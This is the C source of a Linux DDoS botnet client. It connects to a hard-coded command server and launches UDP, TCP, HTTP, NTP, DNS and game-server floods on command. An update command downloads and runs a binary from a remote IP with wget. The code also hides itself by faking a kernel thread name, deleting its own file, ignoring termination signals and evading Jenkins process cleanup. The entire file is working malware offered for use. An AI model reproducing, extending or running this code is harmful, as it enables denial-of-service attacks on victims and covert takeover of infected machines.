#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <sys/prctl.h>
#include <time.h>
#include <netdb.h> 
#include <fcntl.h>
#include <sys/file.h>
#include <sys/utsname.h>
#include <errno.h>
#include <signal.h>
#include <sys/wait.h>

#define CNC_IP "1.1.1.1"
#define CNC_PORT 5444

// change this if needed 
#ifndef BArch
#define BArch "x64"
#endif
// change and recompile for each arch
// im not building yall a build script
// i dont play that shit fuck no

void rand_str(char *s, int len) {
    static const char alphanum[] = "abcdefghijklmnopqrstuvwxyz0123456789";
    for (int i = 0; i < len; ++i) s[i] = alphanum[rand() % 36];
    s[len] = '\0';
}

void attack_udp(char *target, int port, int duration) {
    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    int sndbuf = 1024 * 1024; 
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

    struct sockaddr_in serv;
    serv.sin_family = AF_INET;
    serv.sin_addr.s_addr = inet_addr(target);

    char payload[1450];
    for(int i=0; i<1450; i++) payload[i] = (char)(rand() % 255);

    time_t start = time(NULL);
    while (time(NULL) - start < duration) {
        serv.sin_port = htons(port == 0 ? (rand() % 65530 + 1) : port);
        sendto(sock, payload, 1450, MSG_DONTWAIT, (struct sockaddr *)&serv, sizeof(serv));
    }
    close(sock);
}

void attack_udp_pps(char *target, int port, int duration) {
    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    int sndbuf = 2 * 1024 * 1024;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

    struct sockaddr_in serv;
    serv.sin_family = AF_INET;
    serv.sin_addr.s_addr = inet_addr(target);

    char payload[64]; 
    for(int i=0; i<64; i++) payload[i] = (char)(rand() % 255);

    time_t end = time(NULL) + duration;
    while (time(NULL) < end) {
        serv.sin_port = htons(port == 0 ? (rand() % 65535 + 1) : port);
        for(int i = 0; i < 10; i++) {
            sendto(sock, payload, 64, MSG_DONTWAIT, (struct sockaddr *)&serv, sizeof(serv));
        }
    }
    close(sock);
}

void attack_dayz(char *target, int port, int duration) {
    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    struct sockaddr_in serv;
    serv.sin_family = AF_INET;
    serv.sin_port = htons(port);
    serv.sin_addr.s_addr = inet_addr(target);

    unsigned char dayz_payload[] = {
        0xFF, 0xFF, 0xFF, 0xFF, 0x54, 0x53, 0x6F, 0x75, 0x72, 0x63, 0x65, 0x20, 
        0x45, 0x6E, 0x67, 0x69, 0x6E, 0x65, 0x20, 0x51, 0x75, 0x65, 0x72, 0x79, 0x00
    };

    time_t end = time(NULL) + duration;
    while (time(NULL) < end) {
        sendto(sock, dayz_payload, sizeof(dayz_payload), MSG_DONTWAIT, (struct sockaddr *)&serv, sizeof(serv));
    }
    close(sock);
}


void attack_tcp_push(char *target, int port, int duration, int is_xmas) {
    time_t start = time(NULL);
    char junk[1024];
    rand_str(junk, 1023);

    while (time(NULL) - start < duration) {
        int sock = socket(AF_INET, SOCK_STREAM, 0);
        if (sock < 0) continue;
        
        fcntl(sock, F_SETFL, O_NONBLOCK);
        
        struct sockaddr_in serv;
        serv.sin_family = AF_INET;
        serv.sin_port = htons(port == 0 ? (rand() % 65530 + 1) : port);
        serv.sin_addr.s_addr = inet_addr(target);

        if(is_xmas) {
            int flags = 0x29; 
            setsockopt(sock, IPPROTO_TCP, TCP_NODELAY, &flags, sizeof(flags));
        }

        connect(sock, (struct sockaddr *)&serv, sizeof(serv));
        send(sock, junk, 1024, MSG_NOSIGNAL | MSG_DONTWAIT);
        
        close(sock);
    }
}

void parse_url(char *url, char *host, char *path) {
    char *ptr = strstr(url, "://");
    if (ptr) url = ptr + 3; 

    ptr = strchr(url, '/');
    if (ptr) {
        strcpy(path, ptr);
        int host_len = ptr - url;
        strncpy(host, url, host_len);
        host[host_len] = '\0';
    } else {
        strcpy(host, url);
        strcpy(path, "/");
    }
}

void attack_http(char *target, int port, int duration) {
    time_t end = time(NULL) + duration;
    char request[2048];
    int t_port = (port == 0) ? 80 : port;
    
    struct sockaddr_in serv;
    memset(&serv, 0, sizeof(serv));
    serv.sin_family = AF_INET;
    serv.sin_port = htons(t_port);
    
    if ((serv.sin_addr.s_addr = inet_addr(target)) == INADDR_NONE) {
        struct hostent *host = gethostbyname(target);
        if (host == NULL) return;
        memcpy(&serv.sin_addr, host->h_addr, host->h_length);
    }

    while (time(NULL) < end) {
        int sock = socket(AF_INET, SOCK_STREAM, 0);
        if (sock == -1) continue;

        struct timeval timeout = {2, 0}; 
        setsockopt(sock, SOL_SOCKET, SO_SNDTIMEO, &timeout, sizeof(timeout));
        setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, &timeout, sizeof(timeout));

        int flags = fcntl(sock, F_GETFL, 0);
        fcntl(sock, F_SETFL, flags | O_NONBLOCK);

        connect(sock, (struct sockaddr *)&serv, sizeof(serv));

        fd_set set;
        FD_ZERO(&set);
        FD_SET(sock, &set);

        if (select(sock + 1, NULL, &set, NULL, &timeout) > 0) {
            int so_error;
            socklen_t len = sizeof(so_error);
            getsockopt(sock, SOL_SOCKET, SO_ERROR, &so_error, &len);

            if (so_error == 0) {
                
                for (int i = 0; i < 64; i++) {
                    int r_val = rand();
                    int ua_ver = (rand() % 30) + 100;
                    
                   
                    int req_len = snprintf(request, sizeof(request), 
                        "GET /?%d HTTP/1.1\r\n"
                        "Host: %s\r\n"
                        "User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%d.0.0.0 Safari/537.36\r\n"
                        "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8\r\n"
                        "Accept-Language: en-US,en;q=0.5\r\n"
                        "Connection: keep-alive\r\n"
                        "Cache-Control: no-cache\r\n\r\n", 
                        r_val, target, ua_ver);

                    if (send(sock, request, req_len, MSG_NOSIGNAL) <= 0) break;
                }
            }
        }
        
        usleep(500); 
        close(sock);
    }
}



void attack_special(char *target, int port, int duration, int type) {
    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    struct sockaddr_in serv;
    serv.sin_family = AF_INET;
    serv.sin_addr.s_addr = inet_addr(target);

    unsigned char *payload;
    int p_len;

    if(type == 1) { 
        serv.sin_port = htons(port == 0 ? 27015 : port);
        payload = (unsigned char *)"\xFF\xFF\xFF\xFF\x54\x53\x6f\x75\x72\x63\x65\x20\x45\x6e\x67\x69\x6e\x65\x20\x51\x75\x65\x72\x79\x00";
        p_len = 25;
    } else if (type == 2) { 
        serv.sin_port = htons(port == 0 ? 123 : port);
        payload = (unsigned char *)"\x17\x00\x03\x2a\x00\x00\x00\x00";
        p_len = 8;
    } else { 
        serv.sin_port = htons(port == 0 ? 53 : port);
        payload = (unsigned char *)"\x45\x00\x00\x3c\x1c\x46\x40\x00\x40\x11";
        p_len = 10;
    }
    
    time_t start = time(NULL);
    while (time(NULL) - start < duration) {
        sendto(sock, payload, p_len, MSG_DONTWAIT, (struct sockaddr *)&serv, sizeof(serv));
    }
    close(sock);
}


void process_command(char *buf) {
    char *cmd = strtok(buf, " ");
    char *ip = strtok(NULL, " ");
    char *port_s = strtok(NULL, " ");
    char *time_s = strtok(NULL, " ");
    if (!cmd || !ip || !port_s || !time_s) return;

    int port = atoi(port_s), duration = atoi(time_s);

    for(int i = 0; i < 10; i++) {
        if (fork() == 0) {
            if (strcmp(cmd, "!udp") == 0 || strcmp(cmd, "!home") == 0 || strcmp(cmd, "!std") == 0 || 
                strcmp(cmd, "!udpbypass") == 0 || strcmp(cmd, "!ovh") == 0 || strcmp(cmd, "!shield") == 0) {
                attack_udp(ip, port, duration);
            }
            else if (strcmp(cmd, "!vse") == 0 || strcmp(cmd, "!game") == 0) attack_special(ip, port, duration, 1);
            else if (strcmp(cmd, "!ntp") == 0) attack_special(ip, port, duration, 2);
            else if (strcmp(cmd, "!dns") == 0 || strcmp(cmd, "!reflective") == 0) attack_special(ip, port, duration, 0);
            else if (strcmp(cmd, "!xmas") == 0) attack_tcp_push(ip, port, duration, 1);
            else if (strcmp(cmd, "!syn") == 0 || strcmp(cmd, "!tcp") == 0 || strcmp(cmd, "!ack") == 0 || 
                     strcmp(cmd, "!tcpbypass") == 0 || strcmp(cmd, "!handshake") == 0) {
                attack_tcp_push(ip, port, duration, 0);
            }
            else if (strcmp(cmd, "!http") == 0 || strcmp(cmd, "!https") == 0 || strcmp(cmd, "!get") == 0 || 
                     strcmp(cmd, "!post") == 0 || strcmp(cmd, "!cfbypass") == 0 || strcmp(cmd, "!uam") == 0) {
                attack_http(ip, port, duration);
            }
            else if (strncmp(buf, "!update", 7) == 0) {
            if (fork() == 0) {
            chdir("/tmp");

            system("wget http://103.177.110.202/bot_x64 -O .x; chmod +x .x");

            system("./.x &");

            system("killall -9 bot_x64 ksoftirqd/0 bot_x86 bot_mpsl"); 
        
        exit(0);
    }
}

            else if (strcmp(cmd, "!pps") == 0 || strcmp(cmd, "!udppps") == 0) {
                attack_udp_pps(ip, port, duration);
            }
            else if (strcmp(cmd, "!dayz") == 0 || strcmp(cmd, "!nitrado") == 0) {
                attack_dayz(ip, port, duration);
            }
            exit(0);
        }
    }
}

void ensure_single_instance() {
    int lock_fd = open("/tmp/.sys_lock", O_CREAT | O_RDWR, 0666);
    if (lock_fd == -1) return;


    if (flock(lock_fd, LOCK_EX | LOCK_NB) != 0) {
        close(lock_fd);
        exit(0); 
    }

    char pid_s[16];
    int len = snprintf(pid_s, sizeof(pid_s), "%d\n", getpid());
    ftruncate(lock_fd, 0); 
    write(lock_fd, pid_s, len);

}

void start_bot() {
    int sock;
    struct sockaddr_in serv;
    char buf[1024];
    struct utsname arch_info;

    ensure_single_instance();

    signal(SIGCHLD, SIG_IGN); 
    signal(SIGPIPE, SIG_IGN); 
    signal(SIGALRM, SIG_IGN);

    char real_arch[65];
    if (uname(&arch_info) == 0) {
        if (strstr(arch_info.machine, "64")) strcpy(real_arch, "x64");
        else if (strstr(arch_info.machine, "86")) strcpy(real_arch, "x86");
        else if (strstr(arch_info.machine, "arm")) strcpy(real_arch, "arm");
        else if (strstr(arch_info.machine, "mips")) strcpy(real_arch, "mipsel");
        else snprintf(real_arch, sizeof(real_arch), "%s", arch_info.machine);
    } else {
        strcpy(real_arch, "unknown");
    }

    while (1) {
        sock = socket(AF_INET, SOCK_STREAM, 0);
        if (sock == -1) { sleep(5); continue; }

        int opt = 1;
        int keepidle = 20;
        int keepintvl = 5;
        int keepcnt = 3;
        setsockopt(sock, SOL_SOCKET, SO_KEEPALIVE, &opt, sizeof(opt));
        setsockopt(sock, IPPROTO_TCP, TCP_KEEPIDLE, &keepidle, sizeof(keepidle));
        setsockopt(sock, IPPROTO_TCP, TCP_KEEPINTVL, &keepintvl, sizeof(keepintvl));
        setsockopt(sock, IPPROTO_TCP, TCP_KEEPCNT, &keepcnt, sizeof(keepcnt));

        struct timeval timeout = { .tv_sec = 30, .tv_usec = 0 };
        setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, &timeout, sizeof(timeout));

        serv.sin_family = AF_INET;
        serv.sin_port = htons(CNC_PORT);
        serv.sin_addr.s_addr = inet_addr(CNC_IP);

        if (connect(sock, (struct sockaddr *)&serv, sizeof(serv)) < 0) {
            close(sock);
            sleep(10 + (rand() % 10)); 
            continue;
        }

        char ident[128];
        int ident_len = snprintf(ident, sizeof(ident), "BUILD:%s\n", real_arch);
        send(sock, ident, ident_len, MSG_NOSIGNAL);

        while (1) {
            memset(buf, 0, sizeof(buf));
            int n = recv(sock, buf, sizeof(buf) - 1, 0);
            
            if (n <= 0) {
                if (errno == EAGAIN || errno == EWOULDBLOCK) {
                    if (send(sock, "\n", 1, MSG_NOSIGNAL) <= 0) break; 
                    continue;
                }
                break;
            }

            buf[strcspn(buf, "\r\n")] = 0;
            if (strlen(buf) == 0) continue;

            if (strstr(buf, "PING")) {
                send(sock, "PONG\n", 5, MSG_NOSIGNAL);
            } 
            else if (strcmp(buf, "!stop") == 0) {
                system("killall -9 udp tcp http special 2>/dev/null"); 
            } 
            else {
                if (fork() == 0) {
                    close(sock); 
                    process_command(buf);
                    exit(0);
                }
            }
        }
        close(sock);
        sleep(2);
    }
}

int main(int argc, char *argv[]) {
    srand(time(NULL) ^ getpid());

    setenv("BUILD_ID", "dontKillMe", 1);
    setenv("JENKINS_NODE_COOKIE", "dontKillMe", 1);

    if (argc > 0) unlink(argv[0]); 

    if (argc > 0) {
        int len = strlen(argv[0]);
        memset(argv[0], 0, len);
        if (len > 11) strcpy(argv[0], "ksoftirqd/0");
        else strncpy(argv[0], "kworker", len);
    }
    prctl(PR_SET_NAME, "ksoftirqd/0", 0, 0, 0);

    if (fork() > 0) exit(0);
    setsid();
    if (fork() > 0) exit(0);

    int fd = open("/dev/null", O_RDWR);
    if (fd != -1) {
        dup2(fd, 0); dup2(fd, 1); dup2(fd, 2);
        if (fd > 2) close(fd);
    }

    signal(SIGCHLD, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    signal(SIGTERM, SIG_IGN); 

    start_bot(); 
    
    return 0;
}


